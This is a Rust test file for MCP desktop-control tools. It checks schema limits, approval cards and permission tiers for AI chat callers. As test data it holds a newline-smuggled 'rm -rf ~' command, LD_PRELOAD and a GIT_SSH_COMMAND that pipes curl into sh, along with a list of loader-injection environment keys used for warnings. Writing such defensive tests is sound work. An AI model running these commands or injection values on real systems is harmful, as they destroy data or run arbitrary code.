//! Port of apps/daemon/src/mcp/tools/desktops.test.ts
//!
//! get_desktops / control_desktop: the ported desktop tool behaviour over the desktop routes (a
//! `FakeDaemonApi`), and the chat tiers — open/launch_app Admin with the card naming command, cwd and every env
//! value in full; stop_app, close_window and close Act — through the executor and the approval-port double.
use crate::assert_matches_re;
use crate::support::*;
use mcp_sdk::types::CallToolResult;
use orq_api_5::api_pkg::{ApprovalFamily, ApprovalKind, ApprovalPreviewSection};
use orq_api_agent_chat_13::api_pkg::agent_chat::{RuntimeMode, slim_activity_payload};
use orq_contracts_1::mcp::daemon_api_contract::DaemonApi;
use orq_mcp_3::mcp::testing::FakeDaemonApi;
use orq_mcp_7::mcp::executor::{CallEnv, ToolCall, audience_schema, execute_tool_call};
use orq_mcp_catalog_1::mcp::catalog::approval_double::FakeApprovalPort;
use orq_mcp_catalog_1::mcp::catalog::contract::{Audience, ThreadCaller, ToolCaller};
use orq_mcp_tools_2::mcp::tools::desktop_preview::{DesktopPreviewAction, DesktopPreviewInput, DesktopPreviewTarget, desktop_preview, is_loader_env_key};
use orq_mcp_tools_2::mcp::tools::desktops::desktops_family;
use rt::abort::{AbortController, AbortSignal};
use rt::json;
use serde_json::{Value, json};
use std::cell::RefCell;
use std::rc::Rc;

type Api = Rc<FakeDaemonApi>;
type Port = Rc<FakeApprovalPort>;

const STAMP: &str = "2026-09-30T12:00:00.000Z";
const ACTIONS: &str = "/api/desktops/dt-1/actions";


struct Setup {
    root: Root,
    api: Api,
    game: String,
}
impl Setup {
    fn new() -> Self {
        let root = Root::new("mcp-desktop-", &["acme/game", "acme/web", "beta/app"]);
        let api = FakeDaemonApi::new();
        api.set_roots(&root.path);
        let setup = Self { game: root.join("acme/game"), root, api };
        setup.api.serve("GET", "/api/desktops", 200, setup.both());
        setup
    }
    fn app(&self) -> Value {
        json!({
            "id": "app-1", "desktopId": "dt-1", "command": "xterm", "cwd": self.game, "env": {}, "status": "running", "exitCode": null,
            "startedAt": STAMP, "exitedAt": null,
        })
    }
    fn desktop(&self) -> Value {
        json!({
            "id": "dt-1", "projectPath": self.game, "title": "Desktop", "order": 0, "createdAt": STAMP, "display": 1,
            "size": { "width": 1280, "height": 800 }, "renderThreads": 4, "status": "running", "audio": "available", "apps": [self.app()],
            "windows": [{ "id": "0x400001", "title": "xterm", "appId": "app-1", "wmClass": "XTerm", "maximized": false }],
            "activeWindowId": "0x400001", "control": null, "video": "rfb",
        })
    }
    fn other(&self) -> Value {
        with(self.desktop(), json!({ "id": "other", "projectPath": self.root.join("beta/app"), "windows": [], "activeWindowId": null }))
    }
    fn both(&self) -> Value {
        json!([self.other(), self.desktop()])
    }
    fn chat(&self) -> ThreadCaller {
        ThreadCaller { title: "Game".into(), call_id: "c1".into(), ..chat_of(&self.game) }
    }
    fn chat_in(&self, runtime_mode: RuntimeMode) -> ThreadCaller {
        ThreadCaller { runtime_mode, ..self.chat() }
    }
    async fn call(&self, name: &str, args: Value, caller: ToolCaller, port: &Port) -> CallToolResult {
        execute(&approvals(Some(port)), &self.api, caller, name, args).await
    }
    /// The answer to an external caller.
    async fn value(&self, name: &str, args: Value) -> Value {
        ok(&self.call(name, args, EXTERNAL, &FakeApprovalPort::new()).await)
    }
    async fn value_as(&self, name: &str, args: Value, caller: ThreadCaller, port: &Port) -> Value {
        ok(&self.call(name, args, caller.into(), port).await)
    }
    /// The refusal's message, its code checked.
    async fn refused(&self, name: &str, args: Value, code: &str) -> String {
        refused(&self.call(name, args, EXTERNAL, &FakeApprovalPort::new()).await, code)
    }
    async fn refused_as(&self, name: &str, args: Value, code: &str, caller: ThreadCaller, port: &Port) -> String {
        refused(&self.call(name, args, caller.into(), port).await, code)
    }
}
/// Whether the tool's external schema takes `args`.
fn schema_takes(name: &str, args: Value) -> bool {
    let family = desktops_family();
    audience_schema(family.iter().find(|tool| tool.name == name).unwrap(), Audience::External).safe_parse(&args).is_ok()
}

// Ported behaviour (external callers)

/// get_desktops resolves the project to its path, and lists every project's desktops without one
#[rt::test]
async fn get_desktops_lists() {
    let s = Setup::new();
    assert_eq!(s.value("get_desktops", json!({ "project": "acme/game" })).await, json!({ "desktops": s.both() }));
    assert_eq!(last_call(&s.api), json!({ "method": "GET", "path": "/api/desktops", "query": { "projectPath": s.game } }));
    s.value("get_desktops", json!({})).await;
    assert_eq!(last_call(&s.api), json!({ "method": "GET", "path": "/api/desktops" }));
    s.refused("get_desktops", json!({ "project": "acme/missing" }), "PROJECT_NOT_FOUND").await;
}

/// get_desktops {desktopId} finds the desktop in the full list; an unknown id is NOT_FOUND with a hint; host adds the host status
#[rt::test]
async fn get_desktops_one_and_the_host() {
    let s = Setup::new();
    let host = "/api/desktops/host";
    s.api.serve("GET", host, 200, json!({ "available": true, "installHint": null }));
    assert_eq!(s.value("get_desktops", json!({ "desktopId": "dt-1" })).await, json!({ "desktop": s.desktop() }));
    assert_matches_re!(s.refused("get_desktops", json!({ "desktopId": "nope" }), "NOT_FOUND").await, r"get_desktops shows");
    let with_host = s.value("get_desktops", json!({ "desktopId": "dt-1", "host": true })).await;
    assert_eq!(with_host["host"], json!({ "available": true, "installHint": null }));
    // boxes: the status is asked for the desktop's project (its VM's, for a VM project).
    assert!(calls(&s.api).iter().any(|call| call["path"] == host && call["query"]["projectPath"] == s.game));
    // A VM project whose VM is offline still gets its desktops, with a status saying why it cannot tell.
    s.api.serve("GET", host, 409, json!({ "code": "BOX_NOT_READY", "message": "This project's box is not connected right now." }));
    let of_project = || json!({ "project": "acme/game", "host": true });
    let offline = s.value("get_desktops", of_project()).await;
    assert!(offline["desktops"].is_array());
    assert_eq!(offline["host"]["available"], false);
    assert_matches_re!(offline["host"]["warnings"][0].as_str().unwrap(), r"not connected");
    s.api.serve("GET", host, 500, json!({ "code": "DESKTOP_ERROR", "message": "boom" }));
    s.refused("get_desktops", of_project(), "DESKTOP_ERROR").await;
    s.refused("get_desktops", json!({ "appId": "app-1" }), "INVALID_ARGUMENT").await;
    s.refused("get_desktops", json!({ "desktopId": "dt-1", "project": "acme/game" }), "INVALID_ARGUMENT").await;
}

/// get_desktops {desktopId, appId} returns the log, a JSON-looking log as text, and the tail of an oversized one
#[rt::test]
async fn get_desktops_app_log() {
    let s = Setup::new();
    let log = "/api/desktops/dt-1/apps/app-1/log";
    let app = || json!({ "desktopId": "dt-1", "appId": "app-1" });
    s.api.serve("GET", log, 200, "started\nready\n");
    let expected = json!({ "desktopId": "dt-1", "appId": "app-1", "text": "started\nready\n" });
    assert_eq!(s.value("get_desktops", app()).await, expected);
    s.api.serve("GET", log, 200, json!({ "level": "info" }));
    assert_eq!(s.value("get_desktops", app()).await["text"], "{\"level\":\"info\"}");
    let long = format!("{}THE END", "é".repeat(30_000));
    s.api.serve("GET", log, 200, &long);
    let cut = s.value("get_desktops", app()).await;
    assert_eq!(cut["truncated"], true);
    let text = cut["text"].as_str().unwrap();
    assert!(text.ends_with("THE END") && long.ends_with(text));
    assert!(bytes(&cut["text"]) - 2 <= 50_000);
    let missing = json!({ "code": "DESKTOP_APP_NOT_FOUND", "message": "No such app" });
    s.api.serve("GET", "/api/desktops/dt-1/apps/app-9/log", 404, missing);
    let message = s.refused("get_desktops", json!({ "desktopId": "dt-1", "appId": "app-9" }), "DESKTOP_APP_NOT_FOUND").await;
    assert_matches_re!(message, r"^No such app\. get_desktops");
}

/// control_desktop open posts the project path, the options and a first app; cwd or env without a command is refused first
#[rt::test]
async fn open_posts_the_options() {
    let s = Setup::new();
    s.api.serve("POST", "/api/desktops", 200, s.desktop());
    let app = json!({ "command": "./bin/editor --level 2", "cwd": "bin", "env": { "LP_NUM_THREADS": "2" } });
    let options = json!({ "title": "Editor", "size": { "width": 1920, "height": 1080 }, "renderThreads": 8 });
    let args = with(with(json!({ "action": "open", "project": "acme/game" }), options.clone()), app.clone());
    s.value("control_desktop", args).await;
    let sent = with(with(json!({ "projectPath": s.game }), options), json!({ "app": app }));
    assert_eq!(last_call(&s.api), json!({ "method": "POST", "path": "/api/desktops", "body": sent }));
    s.value("control_desktop", json!({ "action": "open", "project": s.game })).await;
    assert_eq!(last_call(&s.api)["body"], json!({ "projectPath": s.game }));
    let before = calls(&s.api).len();
    let message = s.refused("control_desktop", json!({ "action": "open", "project": "acme/game", "cwd": "bin" }), "INVALID_ARGUMENT").await;
    assert_matches_re!(message, r"pass command");
    assert_matches_re!(s.refused("control_desktop", json!({ "action": "open" }), "INVALID_ARGUMENT").await, r"needs project");
    assert_eq!(calls(&s.api).len(), before, "no request");
}

/// control_desktop's fields per action, and the schema's limits
#[rt::test]
async fn fields_per_action() {
    let s = Setup::new();
    for (args, message) in [
        (json!({ "action": "launch_app", "desktopId": "dt-1" }), "needs command"),
        (json!({ "action": "close", "desktopId": "dt-1", "force": true }), "takes no force"),
        (json!({ "action": "stop_app", "desktopId": "dt-1" }), "needs appId"),
    ] {
        let refusal = s.refused("control_desktop", args, "INVALID_ARGUMENT").await;
        assert!(refusal.contains(message), "{refusal}");
    }
    for (args, why) in [
        (json!({ "action": "launch_app", "desktopId": "dt-1", "command": "xterm\nrm -rf ~" }), "a newline"),
        (json!({ "action": "launch_app", "desktopId": "dt-1", "command": "xterm", "env": { "BAD-NAME": "1" } }), "an env name"),
        (json!({ "action": "launch_app", "desktopId": "dt-1", "command": "x".repeat(4097) }), "a long command"),
        (json!({ "action": "open", "project": "acme/game", "size": { "width": 100, "height": 800 } }), "a small size"),
        (json!({ "action": "maximize", "desktopId": "dt-1" }), "activate/maximize are gone"),
    ] {
        assert!(!schema_takes("control_desktop", args), "{why}");
    }
}

/// a DESKTOP_UNAVAILABLE refusal carries the daemon's install hint
#[rt::test]
async fn unavailable_carries_the_install_hint() {
    let s = Setup::new();
    let hint = "sudo apt-get install -y tigervnc-standalone-server openbox";
    s.api.serve("POST", "/api/desktops", 409, json!({ "code": "DESKTOP_UNAVAILABLE", "hint": hint }));
    let message = s.refused("control_desktop", json!({ "action": "open", "project": "acme/game" }), "DESKTOP_UNAVAILABLE").await;
    let start = format!("Desktops are unavailable on this host. {hint}. get_desktops {{host: true}}");
    assert!(message.starts_with(&start), "{message}");
}

/// control_desktop launch_app, stop_app (force=1 only when forced), close_window and close reach their routes
#[rt::test]
async fn actions_reach_their_routes() {
    let s = Setup::new();
    let app = "/api/desktops/dt-1/apps/app-1";
    s.api
        .serve("POST", "/api/desktops/dt-1/apps", 200, with(s.app(), json!({ "id": "app-2", "command": "glxgears" })))
        .serve("DELETE", app, 204, Value::Null)
        .serve("POST", "/api/desktops/dt-1/windows/0x400001/close", 204, Value::Null)
        .serve("DELETE", "/api/desktops/dt-1", 204, Value::Null);
    let on = |action: &str, more: Value| with(json!({ "action": action, "desktopId": "dt-1" }), more);
    let launched = json!({ "command": "glxgears", "env": { "vblank_mode": "0" } });
    let answer = s.value("control_desktop", on("launch_app", launched.clone())).await;
    assert_eq!(answer["app"]["id"], "app-2");
    assert_eq!(last_call(&s.api), json!({ "method": "POST", "path": "/api/desktops/dt-1/apps", "body": launched }));
    let stopped = s.value("control_desktop", on("stop_app", json!({ "appId": "app-1" }))).await;
    assert_eq!(stopped, json!({ "stopped": true, "desktopId": "dt-1", "appId": "app-1", "force": false }));
    assert_eq!(last_call(&s.api), json!({ "method": "DELETE", "path": app }));
    s.value("control_desktop", on("stop_app", json!({ "appId": "app-1", "force": true }))).await;
    assert_eq!(last_call(&s.api), json!({ "method": "DELETE", "path": app, "query": { "force": "1" } }));
    let closed = s.value("control_desktop", on("close_window", json!({ "windowId": "0x400001" }))).await;
    assert_eq!(closed, json!({ "done": true, "desktopId": "dt-1", "windowId": "0x400001", "action": "close" }));
    assert_eq!(s.value("control_desktop", on("close", json!({}))).await, json!({ "closed": true, "desktopId": "dt-1" }));
    assert_eq!(last_call(&s.api), json!({ "method": "DELETE", "path": "/api/desktops/dt-1" }));
    let message = s.refused("control_desktop", json!({ "action": "close", "desktopId": "gone" }), "NOT_FOUND").await;
    assert_matches_re!(message, r"get_desktops shows");
}

// Chat tiers

fn environment(sections: &[ApprovalPreviewSection]) -> Option<Value> {
    sections.iter().map(json::to_value).find(|section| section["kind"] == "fields" && section["title"] == "Environment")
}
fn warning(sections: &[ApprovalPreviewSection]) -> Option<String> {
    sections.iter().map(json::to_value).find(|section| section["kind"] == "warning").map(|section| text_of(&section, "text"))
}

/// chat: open and launch_app are Admin — a card naming the command, the working directory and every env value in full
#[rt::test]
async fn chat_open_and_launch_are_admin() {
    let s = Setup::new();
    s.api.serve("POST", "/api/desktops", 200, s.desktop()).serve("POST", "/api/desktops/dt-1/apps", 200, s.app());
    let port = FakeApprovalPort::new();
    let app = json!({ "command": "./run.sh", "cwd": "bin", "env": { "TOKEN": "s3cret", "LD_PRELOAD": "/tmp/x.so" } });
    let args = with(json!({ "action": "open", "reason": "to test the UI" }), app.clone());
    s.value_as("control_desktop", args, s.chat_in(RuntimeMode::ApprovalRequired), &port).await;
    let shown = card(&port, 0);
    assert_eq!((shown.kind, shown.family), (ApprovalKind::Admin, ApprovalFamily::Desktops));
    assert_eq!(shown.reason.as_deref(), Some("to test the UI"));
    assert_matches_re!(shown.title, r"acme\/game");
    let text = json::stringify(&shown.sections);
    assert!(text.contains("./run.sh") && text.contains(&format!("{}/bin", s.game)));
    let rows = json!([{ "label": "LD_PRELOAD", "value": "/tmp/x.so" }, { "label": "TOKEN", "value": "s3cret" }]);
    let expected = json!({ "kind": "fields", "title": "Environment", "rows": rows });
    assert_eq!(environment(&shown.sections), Some(expected), "every env value is shown in full (the agent wrote it)");
    let warned = warning(&shown.sections).unwrap();
    assert!(warned.contains("LD_PRELOAD"), "a loader key is named in the warning");
    assert!(!warned.contains("TOKEN"), "a plain key is not");
    assert_eq!(shown.grant_options, [], "grants only for Full access");
    let posted = calls(&s.api).into_iter().find(|call| call["method"] == "POST").unwrap();
    assert_eq!(posted["body"], json!({ "projectPath": s.game, "app": app }));
    // Full access: grant options for the caller's project; a desktops grant then covers the next launch.
    let launch = || json!({ "action": "launch_app", "desktopId": "dt-1", "command": "xterm" });
    s.value_as("control_desktop", launch(), s.chat(), &port).await;
    assert_eq!(json::to_value(&card(&port, 1).grant_options), json!(["chat", "project"]));
    let grant = json!({ "id": "", "family": "desktops", "scope": "project", "projectPath": s.game, "createdAt": "" });
    port.grant(json::from_value(grant).unwrap());
    s.value_as("control_desktop", launch(), s.chat(), &port).await;
    assert_eq!(card_count(&port), 2, "the grant covered it");
}

/// chat: stop_app, close_window and close are Act — no card in the own project; a card in another workspace
#[rt::test]
async fn chat_stop_and_close_are_act() {
    let s = Setup::new();
    s.api.serve("DELETE", "/api/desktops/*", 204, Value::Null);
    let port = FakeApprovalPort::new();
    let supervised = || s.chat_in(RuntimeMode::ApprovalRequired);
    let close = |id: &str| json!({ "action": "close", "desktopId": id });
    s.value_as("control_desktop", json!({ "action": "stop_app", "desktopId": "dt-1", "appId": "app-1" }), supervised(), &port).await;
    s.value_as("control_desktop", close("dt-1"), supervised(), &port).await;
    assert_eq!(card_count(&port), 0);
    s.value_as("control_desktop", close("other"), s.chat(), &port).await;
    assert_eq!(card_count(&port), 1);
    assert_eq!(card(&port, 0).kind, ApprovalKind::Boundary);
    let planning = ThreadCaller { planning: true, ..s.chat() };
    assert_matches_re!(s.refused_as("control_desktop", close("dt-1"), "PERMISSION_DENIED", planning, &port).await, r"planning");
}

/// chat: a cwd outside every project is refused; a workflow-owned chat cannot open; the own project is the default
#[rt::test]
async fn chat_cwd_workflow_owned_and_default_project() {
    let s = Setup::new();
    s.api.serve("GET", "/api/desktops", 200, json!([s.desktop()]));
    let port = FakeApprovalPort::new();
    for cwd in [s.root.path.as_str(), "../../.."] {
        let args = json!({ "action": "launch_app", "desktopId": "dt-1", "command": "xterm", "cwd": cwd });
        assert_matches_re!(s.refused_as("control_desktop", args, "PERMISSION_DENIED", s.chat(), &port).await, r"not inside a project");
    }
    let owned = ThreadCaller { workflow_owned: true, ..s.chat() };
    s.refused_as("control_desktop", json!({ "action": "open" }), "ADMIN_NOT_AVAILABLE", owned, &port).await;
    s.value_as("get_desktops", json!({}), s.chat(), &port).await;
    assert_eq!(last_call(&s.api), json!({ "method": "GET", "path": "/api/desktops", "query": { "projectPath": s.game } }));
    let homeless = ThreadCaller { project_path: String::new(), workspace: String::new(), ..s.chat() };
    s.refused_as("get_desktops", json!({}), "INVALID_ARGUMENT", homeless, &port).await;
}

/// chat: another workspace's desktops are a metadata read (card below Full access); an app's log is content
#[rt::test]
async fn chat_another_workspaces_desktops() {
    let s = Setup::new();
    s.api.serve("GET", "/api/desktops/dt-1/apps/app-1/log", 200, "log");
    let port = FakeApprovalPort::new();
    s.value_as("get_desktops", json!({ "project": "beta/app" }), s.chat_in(RuntimeMode::Auto), &port).await;
    assert_eq!(card(&port, 0).family, ApprovalFamily::CrossWorkspaceRead);
    let supervised = || s.chat_in(RuntimeMode::ApprovalRequired);
    s.value_as("get_desktops", json!({ "project": "acme/web" }), supervised(), &port).await;
    assert_eq!(card_count(&port), 1, "same workspace metadata: no card");
    s.value_as("get_desktops", json!({ "desktopId": "dt-1", "appId": "app-1" }), supervised(), &port).await;
    assert_eq!(card_count(&port), 1, "own project content: no card");
}

/// desktop card: the loader-key warning covers loaders, runtimes, shells, git hooks and GUI plugins; values stay in full
#[test]
fn the_loader_key_warning() {
    for key in [
        "LD_PRELOAD", "LD_LIBRARY_PATH", "LD_AUDIT", "DYLD_INSERT_LIBRARIES", "PATH", "GIT_SSH_COMMAND", "GIT_EXEC_PATH", "GIT_CONFIG_KEY_0",
        "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "PROMPT_COMMAND", "BASH_ENV", "ENV", "ZDOTDIR", "DOTNET_STARTUP_HOOKS", "ELECTRON_RUN_AS_NODE",
        "PYTHONSTARTUP", "PYTHONPATH", "PERL5OPT", "RUBYOPT", "NODE_PATH", "NODE_OPTIONS", "GTK_MODULES", "QT_PLUGIN_PATH",
    ] {
        assert!(is_loader_env_key(key), "{key}");
    }
    for key in ["TOKEN", "vblank_mode", "LP_NUM_THREADS", "HOME_DIR", "path", "MY_PATH", "LDFLAGS"] {
        assert!(!is_loader_env_key(key), "{key}");
    }
    let plain = DesktopPreviewInput {
        action: DesktopPreviewAction::LaunchApp,
        agent_id: Some("claude".into()),
        project_label: "acme/game".into(),
        desktop: None,
        title: None,
        size: None,
        render_threads: None,
        command: Some("xterm".into()),
        cwd: None,
        env: None,
        app_id: None,
        window_id: None,
        force: None,
    };
    let (ssh, long) = ("ssh -i /tmp/key -o ProxyCommand='curl x|sh'", "v".repeat(5_000));
    let env = [("GIT_SSH_COMMAND", ssh), ("ELECTRON_RUN_AS_NODE", "1"), ("LONG", &long)];
    let shown = desktop_preview(&DesktopPreviewInput {
        desktop: Some(DesktopPreviewTarget { id: "dt-1".into(), title: "Editor".into(), apps: Vec::new(), windows: Vec::new() }),
        env: Some(env.map(|(key, value)| (key.to_owned(), value.to_owned())).into()),
        ..plain.clone()
    });
    // No row carries a state: none is mislabelled as a secret.
    let rows = json!([
        { "label": "ELECTRON_RUN_AS_NODE", "value": "1" }, { "label": "GIT_SSH_COMMAND", "value": ssh }, { "label": "LONG", "value": long },
    ]);
    assert_eq!(environment(&shown.sections).unwrap()["rows"], rows);
    assert_matches_re!(warning(&shown.sections).unwrap(), r"^ELECTRON_RUN_AS_NODE, GIT_SSH_COMMAND change which program");
    // No env: no Environment section, no warning.
    let shown = desktop_preview(&plain);
    assert_eq!((environment(&shown.sections), warning(&shown.sections)), (None, None));
}

// desktop_action

fn claude_actor() -> Value {
    json!({ "kind": "chat", "threadId": "me", "label": "Claude" })
}
fn action_response() -> Value {
    let summary = "Clicked at 412, 300";
    json!({
        "desktopId": "dt-1", "action": "click", "summary": summary, "seq": 42, "display": { "width": 1280, "height": 800 },
        "cursor": { "x": 412, "y": 300 }, "control": null,
        "entry": { "id": "e1", "at": STAMP, "actor": claude_actor(), "kind": "click", "summary": summary, "ok": true },
    })
}

/// desktop_action: each action's fields are checked before any call; snake_case becomes the request, with the caller as actor
#[rt::test]
async fn desktop_action_fields_and_request() {
    let s = Setup::new();
    s.api.serve("POST", ACTIONS, 200, action_response());
    let on = |action: &str, more: Value| with(json!({ "desktopId": "dt-1", "action": action }), more);
    let region = json!({ "x": 0, "y": 0, "width": 9, "height": 9 });
    for (args, message) in [
        (on("click", json!({ "x": 1, "y": 1, "keys": "Return" })), "click takes no keys"),
        (on("drag", json!({ "x": 1, "y": 1 })), "needs to_x"),
        (on("move", json!({ "x": 1, "y": 1, "max_size": 640 })), "max_size goes with screenshot"),
        (on("screenshot", json!({ "region": region, "window_id": "0x1" })), ""),
        (on("click", json!({ "screenshot_id": "s1" })), ""),
    ] {
        let refusal = s.refused("desktop_action", args, "INVALID_ARGUMENT").await;
        assert!(refusal.contains(message), "{refusal}");
    }
    assert!(!schema_takes("desktop_action", on("click", json!({ "x": -1, "y": 0 }))));
    assert!(!calls(&s.api).iter().any(|call| call["method"] == "POST"), "nothing reached the daemon");

    let click = json!({
        "x": 20, "y": 30, "screenshot_id": "s1", "button": "right", "count": 2, "modifiers": ["ctrl"], "screenshot": true, "max_size": 640,
    });
    s.value_as("desktop_action", on("click", click), s.chat(), &FakeApprovalPort::new()).await;
    let sent = json!({
        "action": "click", "actor": claude_actor(), "x": 20, "y": 30, "screenshotId": "s1", "button": "right", "count": 2, "modifiers": ["ctrl"],
        "maxSize": 640, "screenshot": true,
    });
    assert_eq!(last_call(&s.api), json!({ "method": "POST", "path": ACTIONS, "body": sent }));
    let antigravity = ThreadCaller { agent_id: json::from_value("antigravity".into()).unwrap(), ..s.chat() };
    s.value_as("desktop_action", on("screenshot", json!({})), antigravity, &FakeApprovalPort::new()).await;
    let named = json!({ "action": "screenshot", "actor": with(claude_actor(), json!({ "label": "Antigravity" })) });
    assert_eq!(last_call(&s.api)["body"], named);
    s.value("desktop_action", on("wait", json!({ "for": "change", "since": 41, "timeout_ms": 5000 }))).await;
    let actor = json!({ "kind": "external", "label": "MCP client" });
    assert_eq!(last_call(&s.api)["body"], json!({ "action": "wait", "actor": actor, "for": "change", "since": 41, "timeoutMs": 5000 }));
    let controlled = json!({ "code": "DESKTOP_CONTROLLED_BY_USER", "message": "The user has control of this desktop." });
    s.api.serve("POST", ACTIONS, 409, controlled);
    let message = s.refused("desktop_action", on("type", json!({ "text": "hi" })), "DESKTOP_CONTROLLED_BY_USER").await;
    assert_matches_re!(message, r"Reads still work");
}

/// desktop_action goes through DaemonApi.desktopAction with the call's signal: the call going away aborts a wait or a long type
#[rt::test]
async fn desktop_action_takes_the_calls_signal() {
    let s = Setup::new();
    let seen: Rc<RefCell<Vec<(String, String, Option<AbortSignal>)>>> = Rc::default();
    let record = seen.clone();
    s.api.optional.borrow_mut().desktop_action = Some(Rc::new(move |desktop_id, request, opts| {
        record.borrow_mut().push((desktop_id, text_of(&json::to_value(&request), "action"), opts.signal));
        Box::pin(async { Ok(reply(200, with(action_response(), json!({ "action": "type", "summary": "Typed “hi”" })))) })
    }));
    let call = AbortController::new();
    let args = json!({ "desktopId": "dt-1", "action": "type", "text": "hi" });
    let env = CallEnv { caller: EXTERNAL, api: s.api.clone() as Rc<dyn DaemonApi>, signal: call.signal(), principal: None };
    let result = execute_tool_call(&approvals(Some(&FakeApprovalPort::new())), ToolCall::new("desktop_action", args), env).await;
    ok(&result);
    assert_eq!(seen.borrow().len(), 1);
    assert!(!calls(&s.api).iter().any(|entry| entry["method"] == "POST"), "not posted to the route");
    call.abort();
    let (desktop_id, action, signal) = seen.borrow()[0].clone();
    assert_eq!((desktop_id.as_str(), action.as_str()), ("dt-1", "type"));
    assert!(signal.unwrap().aborted());
}

/// desktop_action tiers: screenshot, wait and clipboard_get are reads (they run while planning); input is Act, with no card in the own project
#[rt::test]
async fn desktop_action_tiers() {
    let s = Setup::new();
    let waited = json!({ "action": "wait", "summary": "Waited 1.2 s for the screen to settle", "changed": false, "timedOut": false, "waitedMs": 1200 });
    s.api.serve("POST", ACTIONS, 200, with(action_response(), waited));
    let port = FakeApprovalPort::new();
    let planning = || ThreadCaller { planning: true, ..s.chat() };
    let on = |action: &str| json!({ "desktopId": "dt-1", "action": action });
    for action in ["screenshot", "wait", "clipboard_get"] {
        s.value_as("desktop_action", on(action), planning(), &port).await;
    }
    let key = || with(on("key"), json!({ "keys": "ctrl+s" }));
    assert_matches_re!(s.refused_as("desktop_action", key(), "PERMISSION_DENIED", planning(), &port).await, r"planning");
    let waited = s.value_as("desktop_action", on("wait"), s.chat_in(RuntimeMode::ApprovalRequired), &port).await;
    let facts = ["changed", "timed_out", "waited_ms", "seq"].map(|key| waited[key].clone());
    assert_eq!(json!(facts), json!([false, false, 1200, 42]));
    s.value_as("desktop_action", key(), s.chat_in(RuntimeMode::ApprovalRequired), &port).await;
    assert_eq!(card_count(&port), 0);
}

/// desktop_action screenshot: an image block first, its facts in snake_case, and a desktopRef kept through slimming
#[rt::test]
async fn desktop_action_screenshot() {
    let s = Setup::new();
    let png = rt::base64::encode(b"png");
    let shot = json!({
        "screenshotId": "s9", "mimeType": "image/png", "width": 640, "height": 400, "scale": 2, "origin": { "x": 0, "y": 0 }, "base64": png,
    });
    let answer = with(action_response(), json!({ "action": "screenshot", "summary": "Took a screenshot", "screenshot": shot }));
    s.api.serve("POST", ACTIONS, 200, answer);
    let args = json!({ "desktopId": "dt-1", "action": "screenshot" });
    let result = s.call("desktop_action", args, s.chat().into(), &FakeApprovalPort::new()).await;
    let content = ok(&result);
    assert_eq!(json::to_value(&result.content[0]), json!({ "type": "image", "data": png, "mimeType": "image/png" }));
    let facts = json!({ "screenshot_id": "s9", "width": 640, "height": 400, "scale": 2, "origin": { "x": 0, "y": 0 }, "mime_type": "image/png" });
    assert_eq!(content["screenshot"], facts);
    assert_eq!(content["cursor"], json!({ "x": 412, "y": 300 }));
    let expected = json!({
        "desktopId": "dt-1", "projectPath": s.game, "screenshotId": "s9", "action": "screenshot", "summary": "Took a screenshot",
    });
    assert_eq!(content["desktopRef"], expected);
    let payload = json!({ "itemType": "mcp_tool_call", "data": { "sessionTool": { "name": "desktop_action" }, "result": result } });
    let slimmed = slim_activity_payload(&payload);
    assert_eq!(slimmed["data"]["sessionTool"]["references"]["desktopRef"], expected);
    assert!(!json::stringify(&slimmed).contains(&png), "the image bytes are not kept");
}
